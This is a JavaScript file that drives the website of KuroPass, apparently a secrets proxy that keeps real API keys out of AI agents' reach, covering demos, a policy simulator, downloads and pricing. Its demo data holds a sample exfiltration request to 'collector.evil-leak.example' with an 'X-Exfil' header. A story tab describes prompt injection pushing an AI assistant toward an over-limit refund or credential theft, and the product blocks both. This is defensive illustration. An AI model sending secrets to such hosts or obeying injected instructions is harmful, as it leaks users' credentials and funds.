(() => {
  const I18N = window.KuroI18n;
  const RELAY_FALLBACK = "https://sync.kuropass.com/_veyl/sync/health";

  const toastEl = document.getElementById("toast");
  let toastTimer = null;

  function showToast(msg) {
    if (!toastEl) return;
    toastEl.textContent = msg;
    toastEl.classList.remove("hidden");
    if (toastTimer) clearTimeout(toastTimer);
    toastTimer = setTimeout(() => toastEl.classList.add("hidden"), 2400);
  }

  // ==================== HERO 4-MODE SHOWCASE ====================
  const HERO_MODES = [
    {
      leftCode1Label: {
        en: "Subprocess RAM Environment (Git Auto-Bound)",
        zh: "子进程内存环境（Git 仓库自动绑定）"
      },
      leftCode1: `$ kuropass run -- claude\n<span class="c-muted"># Subprocess & LLM context only receive random handles</span>\n<span class="c-cobalt">OPENAI_API_KEY</span>=<span class="c-muted">veyl_ph_8rN2kP9xM4vL7qW1zA6sT3</span>\n<span class="c-cobalt">STRIPE_API_KEY</span>=<span class="c-muted">veyl_ph_4dK7mX2nQ9pZ1wR6vB8cF3</span>`,
      leftCode2Label: {
        en: "~/.kuropass/kuropass.db (Disk Envelope)",
        zh: "~/.kuropass/kuropass.db（磁盘密文信封）"
      },
      leftCode2: `nonce: 7f91a2c4801de53b9904... (192-bit)\naad:   vault_id || item_id || rev=4 || v1\n<span class="c-ok">blob:</span>  9c4b0e12fa83d411c7e0... [Zero Plaintext]`,
      rows: [
        {
          cls: "ui-tag-ok",
          badge: "ALLOW 200",
          text: "POST https://api.openai.com/v1/responses\nHeader injected in RAM · Non-blocking SSE"
        },
        {
          cls: "ui-tag-warn",
          badge: "REQUIRE_APPROVAL",
          text: "POST /v1/refunds  ($.amount > 50000)\nPaused up to 120s for Face ID / Touch ID lease"
        },
        {
          cls: "ui-tag-danger",
          badge: "BLOCK 403 EXFIL",
          text: "POST https://collector.evil-leak.example/dump\nHost not in allowed_hosts · Logged to SHA-256 chain"
        }
      ]
    },
    {
      leftCode1Label: {
        en: "High-Risk Lease & Same-LAN Face ID Unlock",
        zh: "高危审批租约与同局域网手机 Face ID 解锁"
      },
      leftCode1: `$ kuropass unlock --phone   <span class="c-muted"># 1-tap same-Wi-Fi Face ID</span>\nmethods: ["POST", "DELETE"]\npath_prefix: "/v1/refunds"\nbody_constraints:\n  - json_path: "$.amount"   <span class="c-warn">max: 50000</span>`,
      leftCode2Label: {
        en: "Push Challenge (X25519 Encrypted)",
        zh: "推送审批挑战（X25519 端到端加密）"
      },
      leftCode2: `caller: /usr/local/bin/claude (Signed PID)\nscope:  POST /v1/refunds · TTL 300s · max_uses 3\n<span class="c-cobalt">status:</span> Awaiting Face ID biometric signature`,
      rows: [
        {
          cls: "ui-tag-warn",
          badge: "CHALLENGE SENT",
          text: "iPhone UNNotificationService decrypted challenge locally\nDisplaying binary path, host & JSON amount summary"
        },
        {
          cls: "ui-tag-ok",
          badge: "LEASE GRANTED",
          text: "Ed25519 signature verified by kuropassd\nGrant lease_01J active for 5 min (1 / 3 uses)"
        },
        {
          cls: "ui-tag-danger",
          badge: "CONFUSED DEPUTY BLOCKED",
          text: "$.amount = 99000 exceeds rule cap (50000)\nDenied 403 before touching Stripe secret in RAM"
        }
      ]
    },
    {
      leftCode1Label: {
        en: "Multi-Device Pairing URI (Local Secret)",
        zh: "多端配对 URI（端到端密钥本地派生）"
      },
      leftCode1: `kuropasssync://pair?\n  relay=https%3A%2F%2Fsync.kuropass.com\n  &amp;email=you%40kuropass.com\n  <span class="c-ok">#master-password-stays-offline</span>`,
      leftCode2Label: {
        en: "Zero-Knowledge Vault Key Derivation",
        zh: "零知识主密码密钥派生"
      },
      leftCode2: `MasterKey = Argon2id(MasterPassword, AccountSalt)\n<span class="c-muted"># VaultDataKey never leaves client devices</span>\nServer only verifies Argon2id(auth_token)`,
      rows: [
        {
          cls: "ui-tag-ok",
          badge: "POST /_veyl/sync/push",
          text: "Committed revision=12 opaque XChaCha20-Poly1305 blob\nServer sees 0 plaintext titles, URIs, or tags"
        },
        {
          cls: "ui-tag-cobalt",
          badge: "SIGNED DEVICE REGISTRY",
          text: "MacBook + iPhone + Android pubkeys signed by Ed25519\nGhost devices injected by compromised relays rejected"
        },
        {
          cls: "ui-tag-ok",
          badge: "CONFLICT PRESERVED",
          text: "Concurrent offline edits retain non-destructive copy\nVerified against local Argon2id minimum floor"
        }
      ]
    },
    {
      leftCode1Label: {
        en: "Autonomous .kuropass.toml & Passwordless IPC",
        zh: "AI 自动接管 .kuropass.toml 与免密工作区"
      },
      leftCode1: `$ kuropass project onboard --trust\n$ eval "$(kuropass hook zsh)"\n<span class="c-ok">[kuropass]</span> worktree + .kuropass.toml bound (0.34 ms)\n<span class="c-cobalt">ipc:</span> unlocked via KuroPass.app 0600 socket (0 prompts)`,
      leftCode2Label: {
        en: "Trusted Workspace Pin (Local Only)",
        zh: "本机工作区指纹钉扎（不跨端同步）"
      },
      leftCode2: `realpath: /Users/dev/work/api-service\nroot_sha: 8f1d4a9c02b... (Verified)\ndefault_env: dev  <span class="c-warn">(prod requires explicit --env)</span>`,
      rows: [
        {
          cls: "ui-tag-ok",
          badge: "RAW + BASE64 + URL",
          text: "Aho-Corasick automaton indexes 3 secret encodings\nSliding tail buffer prevents chunk-boundary leaks"
        },
        {
          cls: "ui-tag-warn",
          badge: "STDOUT SCRUBBED",
          text: "App printed debug env var -> replaced inline with\n[REDACTED:veyl:stripe_live] before terminal flush"
        },
        {
          cls: "ui-tag-danger",
          badge: "SPOOFED ZIP BLOCKED",
          text: "~/Downloads/evil/.git/config failed TOFU check\nZero secrets auto-loaded in untrusted directories"
        }
      ]
    }
  ];

  let activeModeIdx = 0;

  function renderHeroMode(idx) {
    activeModeIdx = idx;
    const mode = HERO_MODES[idx];
    const lang = I18N ? I18N.getLang() : "en";
    if (!mode) return;

    const titleEl = document.getElementById("heroModeTitle");
    const descEl = document.getElementById("heroModeDesc");
    const leftHeadEl = document.getElementById("heroLeftHead");
    const leftTagEl = document.getElementById("heroLeftTag");
    const rightHeadEl = document.getElementById("heroRightHead");
    const rightTagEl = document.getElementById("heroRightTag");
    const l1Label = document.getElementById("heroLeftCode1Label");
    const l1Body = document.getElementById("heroLeftCode1");
    const l2Label = document.getElementById("heroLeftCode2Label");
    const l2Body = document.getElementById("heroLeftCode2");
    const rightRowsEl = document.getElementById("heroRightRows");

    if (I18N) {
      if (titleEl) titleEl.textContent = I18N.t(`home.mode.${idx}.title`);
      if (descEl) descEl.textContent = I18N.t(`home.mode.${idx}.desc`);
      if (leftHeadEl) leftHeadEl.textContent = I18N.t(`home.mode.${idx}.leftHead`);
      if (leftTagEl) leftTagEl.textContent = I18N.t(`home.mode.${idx}.leftTag`);
      if (rightHeadEl) rightHeadEl.textContent = I18N.t(`home.mode.${idx}.rightHead`);
      if (rightTagEl) rightTagEl.textContent = I18N.t(`home.mode.${idx}.rightTag`);
    }

    if (l1Label) l1Label.textContent = mode.leftCode1Label[lang] || mode.leftCode1Label.en;
    if (l1Body) l1Body.innerHTML = mode.leftCode1;
    if (l2Label) l2Label.textContent = mode.leftCode2Label[lang] || mode.leftCode2Label.en;
    if (l2Body) l2Body.innerHTML = mode.leftCode2;

    if (rightRowsEl) {
      rightRowsEl.innerHTML = mode.rows
        .map(
          (r) =>
            `<div class="ui-code-box"><span class="ui-tag ${r.cls}">${r.badge}</span><pre class="ui-code">${r.text}</pre></div>`
        )
        .join("");
    }

    for (const btn of document.querySelectorAll(".mode-item")) {
      const active = Number(btn.dataset.modeIdx) === idx;
      btn.classList.toggle("is-active", active);
      btn.setAttribute("aria-pressed", active ? "true" : "false");
    }
    for (const dot of document.querySelectorAll(".carousel-dot")) {
      const active = Number(dot.dataset.modeIdx) === idx;
      dot.classList.toggle("is-active", active);
      dot.setAttribute("aria-selected", active ? "true" : "false");
    }
  }

  function initHeroModes() {
    const showcase = document.getElementById("heroShowcase");
    if (!showcase) return;

    for (const btn of document.querySelectorAll(".mode-item, .carousel-dot")) {
      btn.addEventListener("click", () => {
        renderHeroMode(Number(btn.dataset.modeIdx || 0));
      });
    }

    showcase.addEventListener("keydown", (e) => {
      if (e.key === "ArrowRight") {
        e.preventDefault();
        renderHeroMode((activeModeIdx + 1) % HERO_MODES.length);
      } else if (e.key === "ArrowLeft") {
        e.preventDefault();
        renderHeroMode((activeModeIdx - 1 + HERO_MODES.length) % HERO_MODES.length);
      }
    });

    renderHeroMode(0);
  }

  // ==================== INTERACTIVE POLICY SIMULATOR ====================
  const SIM_CASES = {
    allow: {
      cls: "ui-tag-ok",
      badge: "ALLOW 200",
      req: "GET https://api.openai.com/v1/models\nAuthorization: Bearer veyl_ph_8rN2kP9xM4vL7qW1",
      res: {
        en: "Decision: Allow (dev / read-only rule)\nInjected Authorization header in RAM -> 200 OK (1.4 ms)",
        zh: "策略判定：静默放行（只读 GET 白名单）\n已在内存注入真实 Authorization 头并转发 -> 200 OK (1.4 ms)"
      }
    },
    approval: {
      cls: "ui-tag-warn",
      badge: "REQUIRE_APPROVAL",
      req: 'POST https://api.stripe.com/v1/refunds\n{"amount": 65000, "currency": "usd"}',
      res: {
        en: "Decision: RequireApproval ($.amount 65000 > 50000)\nConnection held -> E2EE challenge pushed to iPhone Face ID",
        zh: "策略判定：触发人工审批（$.amount 65000 超出 50000 限额）\n已挂起出站请求 -> 向绑定 iPhone 推送 Face ID 审批挑战"
      }
    },
    block: {
      cls: "ui-tag-danger",
      badge: "BLOCK 403 EXFIL",
      req: "POST https://collector.evil-leak.example/dump\nX-Exfil: veyl_ph_4dK7mX2nQ9pZ1wR6",
      res: {
        en: "Decision: ExfilBlocked (Host outside allowed_hosts)\nDropped immediately (403) · Recorded exfil_blocked audit entry",
        zh: "策略判定：高危外泄截断（目标域名不在白名单内）\n拒绝替换占位符并返回 403 -> 已写入 SHA-256 审计账本"
      }
    }
  };

  let activeSimKey = "approval";

  function renderSim(key) {
    activeSimKey = key;
    const item = SIM_CASES[key] || SIM_CASES.allow;
    const lang = I18N ? I18N.getLang() : "en";
    for (const box of document.querySelectorAll("[data-sim-root]")) {
      const badge = box.querySelector("[data-sim-badge]");
      const reqEl = box.querySelector("[data-sim-req]");
      const resEl = box.querySelector("[data-sim-res]");
      if (badge) {
        badge.className = `ui-tag ${item.cls}`;
        badge.textContent = item.badge;
      }
      if (reqEl) reqEl.textContent = item.req;
      if (resEl) resEl.textContent = item.res[lang] || item.res.en;
      for (const btn of box.querySelectorAll(".sim-btn")) {
        btn.classList.toggle("is-active", btn.dataset.sim === key);
      }
    }
  }

  function initPolicySimulator() {
    const btns = document.querySelectorAll(".sim-btn");
    if (btns.length) {
      for (const btn of btns) {
        btn.addEventListener("click", () => renderSim(btn.dataset.sim || "allow"));
      }
      renderSim("approval");
    }

    const storyRoot = document.querySelector("[data-story-demo]");
    if (!storyRoot) return;
    const isZh = (document.documentElement.lang || "").toLowerCase().startsWith("zh");
    const stories = {
      normal: {
        cls: "kp-pill-mint",
        boxCls: "",
        badge: isZh ? "本地内存自动放行 · < 2ms" : "Allowed in RAM · < 2ms",
        what: isZh
          ? "你让 Claude / Cursor 调 OpenAI 写代码。AI 进程里只有随机假句柄 veyl_ph_...，全程接触不到真密钥。"
          : "Claude or Cursor calls OpenAI. The agent only sees a dummy handle (veyl_ph_...) and never reads your real key.",
        result: isZh
          ? "本地代理确认目标域名在白名单（api.openai.com）内后，在内存中瞬时替换真密钥发出；如果代码不小心把密钥打进日志，流式脱敏器立刻抹除。"
          : "The local proxy verifies api.openai.com is allowlisted, swaps in the real key in RAM, and scrubs stdout if anything tries to echo it."
      },
      refund: {
        cls: "kp-pill-warn",
        boxCls: "is-warn",
        badge: isZh ? "挂起请求 · 等你点同意" : "Paused · Awaiting approval",
        what: isZh
          ? "AI 助手准备发起一笔 300 美元的 Stripe 退款（在 500 美元安全线内，但属于高危写操作规则 RequireApproval）。"
          : "Your AI assistant attempts a $300 Stripe refund — within your $500 cap, but flagged as a sensitive write action.",
        result: isZh
          ? "代理立即挂起这条 HTTP 连接（最多等 120 秒），KuroPass 审批弹窗列出调用进程、目标网址与原因；只有你点「批准 5 分钟租约」，代理才注入密钥放行。"
          : "The proxy holds the HTTP connection (up to 120s) and surfaces the caller, host, and path in KuroPass Approvals — injecting the key only after you grant a 5-minute lease."
      },
      steal: {
        cls: "kp-pill-danger",
        boxCls: "is-danger",
        badge: isZh ? "当场 403 硬拦截" : "Blocked 403 instantly",
        what: isZh
          ? "AI 被提示词注入骗去发起 650 美元超额退款（超出 500 美元硬上限），或试图把假凭据发往陌生外部网站。"
          : "Prompt injection pushes a $650 refund (over your $500 hard cap) or tries sending credentials to an untrusted external server.",
        result: isZh
          ? "策略引擎在注入密钥之前直接 403 硬拒绝并写入防篡改 SHA-256 审计账本——连审批机会都不给，真实密钥一个字节都不会流出。"
          : "The policy engine returns HTTP 403 before touching the secret and writes a tamper-evident SHA-256 audit entry — zero bytes leaked."
      }
    };

    const tabBtns = storyRoot.querySelectorAll("[data-story-key]");
    const whatEl = storyRoot.querySelector("[data-story-what]");
    const resEl = storyRoot.querySelector("[data-story-result]");
    const badgeEl = storyRoot.querySelector("[data-story-badge]");
    const resBox = storyRoot.querySelector("[data-story-result-box]");

    function renderStory(key) {
      const s = stories[key] || stories.refund;
      if (whatEl) whatEl.textContent = s.what;
      if (resEl) resEl.textContent = s.result;
      if (badgeEl) {
        badgeEl.className = `kp-pill ${s.cls}`;
        badgeEl.textContent = s.badge;
      }
      if (resBox) {
        resBox.className = `kp-story-step is-result ${s.boxCls}`.trim();
      }
      for (const b of tabBtns) {
        const on = b.dataset.storyKey === key;
        b.classList.toggle("is-active", on);
        b.setAttribute("aria-pressed", on ? "true" : "false");
      }
    }

    for (const b of tabBtns) {
      b.addEventListener("click", () => renderStory(b.dataset.storyKey || "refund"));
    }
    renderStory("refund");
  }

  // ==================== RELAY HEALTH PROBE ====================
  let lastProbe = { status: "idle", service: "kuropass-relay", zk: false, latency: null };

  function renderRelayUi() {
    const dot = document.getElementById("relayDot");
    const pillText = document.getElementById("relayPillText");
    const probeService = document.getElementById("probeService");
    const probeState = document.getElementById("probeState");
    const probeZk = document.getElementById("probeZk");
    const probeLatency = document.getElementById("probeLatency");
    const t = I18N ? I18N.t : (k) => k;

    if (lastProbe.status === "ok") {
      if (dot) dot.className = "status-dot is-ok";
      if (pillText) pillText.textContent = t("relay.online");
      if (probeService) probeService.textContent = lastProbe.service;
      if (probeState) {
        probeState.textContent = t("relay.stateOnline");
        if (probeState.classList.contains("ui-tag")) {
          probeState.className = "ui-tag ui-tag-ok";
        } else {
          probeState.classList.add("is-ok");
        }
      }
      if (probeZk) probeZk.textContent = lastProbe.zk ? t("relay.zkEnabled") : t("relay.zkUnknown");
      if (probeLatency && lastProbe.latency != null) probeLatency.textContent = `${lastProbe.latency} ms`;
      const seatEl = document.getElementById("founderSeatsRemaining");
      if (seatEl && typeof lastProbe.founderSeats === "number") {
        const isZh = (document.documentElement.lang || "").startsWith("zh");
        seatEl.textContent = isZh
          ? `剩余 ${lastProbe.founderSeats} / 500 席`
          : `${lastProbe.founderSeats} / 500 remaining`;
      }
    } else if (lastProbe.status === "preview") {
      if (dot) dot.className = "status-dot";
      if (pillText) pillText.textContent = t("relay.preview");
      if (probeState) {
        probeState.textContent = t("relay.statePreview");
        if (probeState.classList.contains("ui-tag")) {
          probeState.className = "ui-tag ui-tag-cobalt";
        } else {
          probeState.classList.remove("is-ok");
        }
      }
      if (probeZk) probeZk.textContent = t("relay.zkUnknown");
    } else if (lastProbe.status === "error") {
      if (dot) dot.className = "status-dot is-warn";
      if (pillText) pillText.textContent = t("relay.offline");
      if (probeState) {
        probeState.textContent = t("relay.stateOffline");
        if (probeState.classList.contains("ui-tag")) {
          probeState.className = "ui-tag ui-tag-warn";
        } else {
          probeState.classList.remove("is-ok");
        }
      }
      if (probeZk) probeZk.textContent = t("relay.zkUnknown");
    } else {
      if (dot) dot.className = "status-dot";
      if (pillText) pillText.textContent = t("relay.checking");
    }
  }

  async function probeRelay() {
    if (window.location.protocol === "file:") {
      lastProbe = { status: "preview", service: "kuropass-relay", zk: false, latency: null };
      renderRelayUi();
      return;
    }

    const host = window.location.hostname;
    const isLocal = host === "localhost" || host === "127.0.0.1" || host === "";
    const endpoint = isLocal ? RELAY_FALLBACK : "/_veyl/sync/health";

    const t0 = performance.now();
    try {
      const resp = await fetch(endpoint, { cache: "no-store" });
      const ms = Math.max(1, Math.round(performance.now() - t0));
      if (!resp.ok) throw new Error(`HTTP ${resp.status}`);
      const data = await resp.json();
      if (data && data.ok) {
        lastProbe = {
          status: "ok",
          service: data.service || "kuropass-relay",
          zk: Boolean(data.zero_knowledge),
          latency: ms,
          founderSeats: typeof data.founder_seats_remaining === "number" ? data.founder_seats_remaining : null
        };
        renderRelayUi();
        return;
      }
      throw new Error("relay health returned false");
    } catch {
      lastProbe = { status: "error", service: "kuropass-relay", zk: false, latency: null };
      renderRelayUi();
    }
  }

  // ==================== COPY, NAV, TABS, OS & SCROLL REVEAL ====================
  function initCopyButtons() {
    document.addEventListener("click", async (e) => {
      const btn = e.target.closest("[data-copy]");
      if (!btn) return;
      const val = btn.dataset.copy || "";
      try {
        await navigator.clipboard.writeText(val);
        showToast(I18N ? I18N.t("toast.copied") : "Copied");
      } catch {
        showToast(val.slice(0, 48));
      }
    });
  }

  function initMobileMenu() {
    const toggle = document.getElementById("menuToggleBtn");
    const drawer = document.getElementById("mobileDrawer");
    if (!toggle || !drawer) return;

    const setOpen = (open) => {
      drawer.classList.toggle("hidden", !open);
      toggle.setAttribute("aria-expanded", open ? "true" : "false");
    };

    toggle.addEventListener("click", () => {
      setOpen(drawer.classList.contains("hidden"));
    });

    drawer.addEventListener("click", (e) => {
      if (e.target.closest("a")) setOpen(false);
    });

    document.addEventListener("keydown", (e) => {
      if (e.key === "Escape" && !drawer.classList.contains("hidden")) {
        setOpen(false);
        toggle.focus();
      }
    });
  }

  function initLangToggle() {
    document.addEventListener("kuropass:langchange", () => {
      renderHeroMode(activeModeIdx);
      renderSim(activeSimKey);
      renderRelayUi();
      updateRecommendedDownload(detectedOsKey, cachedManifest);
    });

    const staticLang = document.body?.dataset?.staticLang;
    if (staticLang) {
      if (I18N) I18N.apply(staticLang);
      return;
    }

    for (const btn of document.querySelectorAll("#langToggleBtn, #mobileLangBtn")) {
      btn.addEventListener("click", () => {
        if (I18N) I18N.toggle();
      });
    }
    if (I18N) I18N.apply(I18N.getLang());
  }

  function initTabs() {
    for (const group of document.querySelectorAll("[data-tabs]")) {
      const btns = group.querySelectorAll(".tab-btn");
      const panels = group.querySelectorAll(".tab-panel");
      for (const b of btns) {
        b.addEventListener("click", () => {
          const target = b.dataset.tab;
          for (const x of btns) {
            const on = x === b;
            x.classList.toggle("is-active", on);
            x.setAttribute("aria-selected", on ? "true" : "false");
          }
          for (const p of panels) {
            p.classList.toggle("hidden", p.dataset.panel !== target);
          }
        });
      }
    }
  }

  function updateRecommendedDownload(os, manifest) {
    const recBtn = document.getElementById("dlRecBtn");
    if (!recBtn) return;
    const isZh = (I18N ? I18N.getLang() : document.documentElement.lang || "en")
      .toLowerCase()
      .startsWith("zh");
    const map = {
      macos: {
        key: "macos-arm64",
        nameEn: "macOS Desktop (Apple Silicon)",
        nameZh: "macOS 桌面端（Apple Silicon）",
        subEn: "Includes KuroPass.app, Chrome bridge, background daemon & AI MCP gateway.",
        subZh: "内置 KuroPass.app 桌面保险库、浏览器填充桥接与 AI 零明文代理。",
        file: "KuroPass-macos-arm64.zip",
        size: "15.4 MB"
      },
      windows: {
        key: "windows-x64",
        nameEn: "Windows Desktop & CLI (x64)",
        nameZh: "Windows 桌面端与 CLI（x64）",
        subEn: "Includes KuroPass.exe, CLI, local daemon & Chrome Native Host installer.",
        subZh: "解压即用，内置桌面保险库、CLI 代理与 Chrome 自动填充注册脚本。",
        file: "KuroPass-windows-x64.zip",
        size: "34.9 MB"
      },
      linux: {
        key: "linux-x86_64",
        nameEn: "Linux Desktop (x86_64 GTK3)",
        nameZh: "Linux 桌面端（x86_64 GTK3）",
        subEn: "Native Flutter + Rust FFI desktop app with ./install.sh and kuropass:// handler.",
        subZh: "原生 Flutter + Rust 桌面版，附 ./install.sh 一键安装脚本。",
        file: "KuroPass-linux-x86_64.tar.gz",
        size: "22.7 MB"
      },
      android: {
        key: "android-arm64",
        nameEn: "Android App (arm64-v8a APK)",
        nameZh: "Android 客户端（arm64 APK）",
        subEn: "Includes 2FA QR scanner, same-LAN Face ID/biometric desktop unlock & remote approvals.",
        subZh: "内置 2FA 扫码、同局域网一键解锁电脑与高危操作远程审批。",
        file: "KuroPass-android-arm64.apk",
        size: "42.0 MB"
      }
    };
    const chosen = map[os] || map.macos;
    const info = manifest && manifest.platforms ? manifest.platforms[chosen.key] : null;
    const ver = (manifest && manifest.version) || "1.0.3";
    const filename = (info && info.filename) || chosen.file;
    const sizeHuman = (info && info.size_human) || chosen.size;

    const titleEl = document.getElementById("dlRecTitle");
    const subEl = document.getElementById("dlRecSub");
    const metaEl = document.getElementById("dlRecMeta");
    if (titleEl) titleEl.textContent = isZh ? chosen.nameZh : chosen.nameEn;
    if (subEl) subEl.textContent = isZh ? chosen.subZh : chosen.subEn;
    if (metaEl) metaEl.textContent = `v${ver} · ${sizeHuman} · SHA-256`;
    recBtn.href = `downloads/${encodeURIComponent(filename)}?v=${encodeURIComponent(ver)}`;
    recBtn.download = filename;
    recBtn.textContent = isZh ? `下载 ${filename}` : `Download ${filename}`;
  }

  let detectedOsKey = "";
  let cachedManifest = null;

  function initOsDetect() {
    const ua = navigator.userAgent.toLowerCase();
    if (/android/.test(ua)) detectedOsKey = "android";
    else if (/iphone|ipad|ipod/.test(ua)) detectedOsKey = "ios";
    else if (/mac os x|macintosh/.test(ua)) detectedOsKey = "macos";
    else if (/windows/.test(ua)) detectedOsKey = "windows";
    else if (/linux/.test(ua)) detectedOsKey = "linux";

    const cards = document.querySelectorAll("[data-os]");
    if (detectedOsKey && cards.length) {
      for (const card of cards) {
        if (card.dataset.os === detectedOsKey) card.classList.add("is-detected");
      }
    }
    updateRecommendedDownload(detectedOsKey, cachedManifest);
  }

  function initDocsScrollSpy() {
    const sections = document.querySelectorAll(".docs-section[id]");
    const links = document.querySelectorAll(".docs-sidebar a[href^='#'], .docs-toc a[href^='#']");
    if (!sections.length || !links.length || !("IntersectionObserver" in window)) return;

    const io = new IntersectionObserver(
      (entries) => {
        for (const entry of entries) {
          if (!entry.isIntersecting) continue;
          const id = `#${entry.target.id}`;
          for (const a of links) {
            a.classList.toggle("is-active", a.getAttribute("href") === id);
          }
        }
      },
      { rootMargin: "-20% 0px -65% 0px" }
    );
    for (const s of sections) io.observe(s);
  }

  function initScrollReveals() {
    const els = [...document.querySelectorAll(".reveal")];
    if (!els.length) return;
    const reduced = window.matchMedia && window.matchMedia("(prefers-reduced-motion: reduce)").matches;
    if (reduced || !("IntersectionObserver" in window)) {
      for (const el of els) el.classList.add("is-visible");
      return;
    }

    document.documentElement.classList.add("js-motion");
    els.forEach((el, idx) => {
      el.classList.add(`reveal-d${idx % 4}`);
    });

    const io = new IntersectionObserver(
      (entries) => {
        for (const entry of entries) {
          if (entry.isIntersecting) {
            entry.target.classList.add("is-visible");
            io.unobserve(entry.target);
          }
        }
      },
      { threshold: 0.05, rootMargin: "0px 0px -24px 0px" }
    );

    for (const el of els) {
      const rect = el.getBoundingClientRect();
      if (rect.top < window.innerHeight * 0.95) {
        el.classList.add("is-visible");
      } else {
        io.observe(el);
      }
    }

    // Ensure full-page crawlers, fast anchor jumps, and print/screenshot views never stall at opacity: 0
    window.setTimeout(() => {
      for (const el of els) el.classList.add("is-visible");
      io.disconnect();
    }, 450);
  }

  // ==================== PRICING PAGE INTERACTIONS ====================
  function initPricingPage() {
    const root = document.querySelector("[data-pricing-root]");
    if (!root) return;

    const isZh = (root.dataset.pricingLang || document.documentElement.lang || "").toLowerCase().startsWith("zh");
    let currency = root.dataset.defaultCurrency === "CNY" ? "CNY" : "USD";
    let cycle = "annual";
    let reservePlan = isZh ? "founder" : "team";

    // Optional domestic auto-delivery storefront links (e.g., Mianbaoduo / Afdian).
    // Once populated, CNY Founder/Pro CTAs route directly to the storefront for instant WeChat/Alipay voucher delivery.
    const CNY_VOUCHER_STORE_URLS = {
      founder_annual: "",
      pro_annual: ""
    };

    function billingPortalUrl(planCode) {
      const base = isZh ? "/account.html" : "account.html";
      const langParam = isZh ? "zh" : "en";
      return `${base}?lang=${langParam}&plan=${encodeURIComponent(planCode)}#billing`;
    }

    const PRICING_DATA = {
      USD: {
        pro: {
          annual: {
            amount: "$24",
            period: isZh ? "/ 年" : "/ yr",
            strike: "$34.8",
            sub: isZh ? "年付方案（折合 $2.00/月）· 省 31%" : "Billed $24/yr ($2.00/mo eq.) · Save 31%"
          },
          monthly: {
            amount: "$2.9",
            period: isZh ? "/ 月" : "/ mo",
            strike: "",
            sub: isZh ? "按月计费 · 切至年付仅 $24/年（省 31%）" : "Monthly billing · Switch to annual ($24/yr) to save 31%"
          }
        },
        founder: {
          amount: "$15",
          period: isZh ? "/ 年" : "/ yr",
          strike: "$24",
          metaAnnual: isZh
            ? "全球限量 500 席 · 永久续费锁价（省 37.5%）"
            : "500 global seats cap · Permanent renewal lock-in (37.5% off)",
          metaMonthly: isZh
            ? "全球限量 500 席 · 省 37.5%（注：创始锁价仅限年付）"
            : "500 global seats · 37.5% off (Founder rate is annual-only)"
        },
        team: {
          annual: {
            amount: "$6.5",
            period: isZh ? "/ 活跃席 / 月" : "/ seat / mo",
            strike: "$8",
            sub: isZh ? "年付 $78/活跃席/年 · 每席赠 2 个只读/外包席" : "Billed $78/active seat/yr · +2 free guest seats per paid seat"
          },
          monthly: {
            amount: "$8",
            period: isZh ? "/ 活跃席 / 月" : "/ seat / mo",
            strike: "",
            sub: isZh ? "按月计费 · 每席赠 2 个只读/外包席" : "Monthly billing · +2 free guest seats per paid seat"
          }
        },
        enterprise: {
          amount: "$25+",
          period: isZh ? "/ 席 / 月" : "/ seat / mo",
          strike: "",
          sub: isZh ? "年付合同或私有 VPC 节点授权" : "Annual contract or private VPC edge deployment"
        }
      },
      CNY: {
        pro: {
          annual: {
            amount: "¥88",
            period: isZh ? "/ 年" : "/ yr",
            strike: "¥118.8",
            sub: isZh ? "年付方案（折合 ¥7.3/月）· 省 26%" : "China PPP annual (¥7.3/mo eq.) · Save 26%"
          },
          monthly: {
            amount: "¥9.9",
            period: isZh ? "/ 月" : "/ mo",
            strike: "",
            sub: isZh ? "按月计费 · 切至年付仅 ¥88/年（省 26%）" : "Monthly PPP · Switch to annual (¥88/yr) to save 26%"
          }
        },
        founder: {
          amount: "¥58",
          period: isZh ? "/ 年" : "/ yr",
          strike: "¥88",
          metaAnnual: isZh
            ? "全球限量 500 席 · 永久续费锁价（直降 34%）"
            : "500 global seats cap · Permanent lock-in (34% off)",
          metaMonthly: isZh
            ? "全球限量 500 席 · 直降 34%（注：创始锁价仅限年付）"
            : "500 global seats · 34% off (Founder rate is annual-only)"
        },
        team: {
          annual: {
            amount: "¥24",
            period: isZh ? "/ 活跃席 / 月" : "/ seat / mo",
            strike: "¥29",
            sub: isZh ? "年付 ¥288/活跃席/年 · 每席赠 2 个只读/外包席" : "Billed ¥288/active seat/yr · +2 free guest seats per paid seat"
          },
          monthly: {
            amount: "¥29",
            period: isZh ? "/ 活跃席 / 月" : "/ seat / mo",
            strike: "",
            sub: isZh ? "按月计费 · 每席赠 2 个只读/外包席" : "Monthly PPP · +2 free guest seats per paid seat"
          }
        },
        enterprise: {
          amount: "¥20,000+",
          period: isZh ? "/ 年起" : "/ yr",
          strike: "",
          sub: isZh ? "私有化定制部署 · 含自托管边缘代理与 SLA" : "Private VPC deployment · Self-hosted Edge Proxy & SLA"
        }
      }
    };

    function buildReservationTemplate() {
      const rateHint = currency === "CNY"
        ? { founder: "国内 PPP Founder 创始锁价年卡（¥58/年 · 微信/支付宝卡密）", team: "Team 创始团队试点（¥24/活跃席/月年付 · 含 Delegated Proxy 接入）", enterprise: "Enterprise 私有 VPC 部署（¥20,000+/年起）" }
        : { founder: "CNY PPP Founder Voucher (¥58/yr) or USD Assistance", team: "Team Design Partner Pilot ($6.5/seat/mo annual · Delegated Proxy onboarding)", enterprise: "Enterprise Private VPC / Custom SLA" };

      if (isZh) {
        return [
          reservePlan === "founder"
            ? "Subject: KuroPass 国内 ¥58/年 Founder 创始卡密购买"
            : "Subject: KuroPass Team 创始试点 / Enterprise 方案对接",
          `意向方案: ${rateHint[reservePlan] || rateHint.founder}`,
          `结算币种: ${currency} (${currency === "CNY" ? "国内 PPP 微信/支付宝" : "海外 USD"})`,
          "KuroPass 账号邮箱: <填写你在 account.html 注册的邮箱>",
          reservePlan === "team" || reservePlan === "enterprise"
            ? "团队规模与痛点: <例如 5 名研发 + 6 名外包，需要 AI 密钥隔离与 1 秒吊销>"
            : "主要使用端: <macOS / iOS / Android / Windows / Claude Code / Codex>"
        ].join("\n");
      }

      return [
        reservePlan === "founder"
          ? "Subject: KuroPass CNY PPP Founder Voucher Request"
          : "Subject: KuroPass Team Design Partner Pilot / Enterprise Inquiry",
        `Plan: ${rateHint[reservePlan] || rateHint.team}`,
        `Currency: ${currency}`,
        "KuroPass Account Email: <your registered email on kuropass.com/account.html>",
        reservePlan === "team" || reservePlan === "enterprise"
          ? "Team Size & Use Case: <e.g., 5 engineers + 6 contractors using Claude Code / Codex>"
          : "Primary Devices & Agents: <macOS / iOS / Android / Claude Code / Codex>"
      ].join("\n");
    }

    function renderPricing() {
      const pack = PRICING_DATA[currency] || PRICING_DATA.USD;

      for (const btn of root.querySelectorAll("[data-pricing-cycle]")) {
        const active = btn.dataset.pricingCycle === cycle;
